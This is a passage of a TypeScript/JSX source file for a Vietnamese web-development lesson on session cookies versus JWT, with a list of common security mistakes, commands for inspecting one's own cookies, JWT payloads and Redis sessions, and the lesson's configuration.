        <li>Cookie thiếu <code>HttpOnly</code>/<code>Secure</code>; GET có tác dụng phụ (SameSite=Lax vẫn kèm cookie cho GET điều hướng).</li>
        <li>Lưu refresh token dạng rõ trong DB: lộ DB là lộ mọi phiên. Lưu hash.</li>
        <li>Nhiều request song song cùng refresh bằng một token, tự kích hoạt reuse detection. Gom về một lời gọi refresh.</li>
        <li>Đặt dữ liệu thay đổi thường xuyên (quyền, số dư) vào JWT: token cũ mang quyền cũ tới khi hết hạn.</li>
      </ul>

      <h2>Tự quan sát</h2>
      <pre>
        <code>{`# Xem cookie và cờ của nó
curl -i -X POST https://api.example.com/login -d 'email=a@b.c&password=...' | grep -i set-cookie

# Giải payload JWT ngay trong terminal (chỉ đọc, không kiểm chữ ký)
echo 'eyJzdWIiOiI3Iiwicm9sZSI6InVzZXIifQ' | base64 -d

# Xem phiên trong Redis
redis-cli --scan --pattern 'sess:*' | head
redis-cli TTL sess:<sid>

# DevTools → Application → Cookies: cột HttpOnly, Secure, SameSite`}</code>
      </pre>
      <p>
        Liên quan: <a href="#/lesson/web-security">Bảo mật web (XSS, CSRF)</a>, <a href="#/lesson/oauth2-oidc">OAuth2 & OIDC</a>,{' '}
        <a href="#/lesson/redis-cache">Redis</a>, <a href="#/lesson/stateless-scaling">Stateless & scale ngang</a>,{' '}
        <a href="#/lesson/tls-handshake">TLS</a>.
      </p>
    </>
  );
}

const lesson: Lesson<S> = {
  id: 'auth-session-jwt',
  section: 'api',
  order: 702,
  level: 'Junior',
  title: 'Xác thực: session cookie vs JWT',
  short: 'Session vs JWT',
  summary:
    'Đăng nhập xong server nhớ bạn thế nào? So sánh session lưu ở server với JWT tự chứa, refresh token và cách thu hồi.',
  code: [
    { name: 'session', lang: 'go', source: '', variants: SESSION, caption: 'Session id trong cookie, phiên ở Redis' },
    { name: 'jwt', lang: 'go', source: '', variants: JWT, caption: 'JWT + refresh token xoay vòng' },
    { name: 'browser.js', lang: 'text', source: BROWSER_JS, caption: 'Code chạy trên trình duyệt (JavaScript)' },
  ],
  inputs: [
    {
      key: 'mech',
      label: 'Cơ chế',
      type: 'select',
      options: [
        { value: 'session', label: 'Session id + Redis' },
        { value: 'jwt', label: 'JWT + refresh token' },
      ],
    },
    {
      key: 'scenario',
      label: 'Kịch bản',
      type: 'select',
      options: [
        { value: 'normal', label: 'Bình thường: hết hạn, gia hạn' },
        { value: 'logout', label: 'Đăng xuất / thu hồi' },
        { value: 'xss', label: 'Bị XSS: token có bị đánh cắp?' },
      ],
    },
    {
      key: 'storage',
      label: 'Nơi frontend giữ token (JWT)',
      type: 'select',
      options: [
        { value: 'memory', label: 'Bộ nhớ JS + cookie HttpOnly' },
        { value: 'local', label: 'localStorage' },
      ],
      hint: 'Chỉ áp dụng khi cơ chế là JWT',
    },
  ],
  defaults: { mech: 'session', scenario: 'normal', storage: 'memory' },
  build,
  View,
  Explain,
  legend: [
    { tone: 'app', label: 'Request của trình duyệt' },
    { tone: 'ok', label: 'Thành công / được bảo vệ' },
    { tone: 'hw', label: 'Redis / DB' },
    { tone: 'danger', label: 'Kẻ tấn công / bị từ chối' },
    { tone: 'kernel', label: 'JWT header' },
    { tone: 'dns', label: 'JWT payload' },
    { tone: 'net', label: 'JWT chữ ký' },
  ],
};

export default lesson;
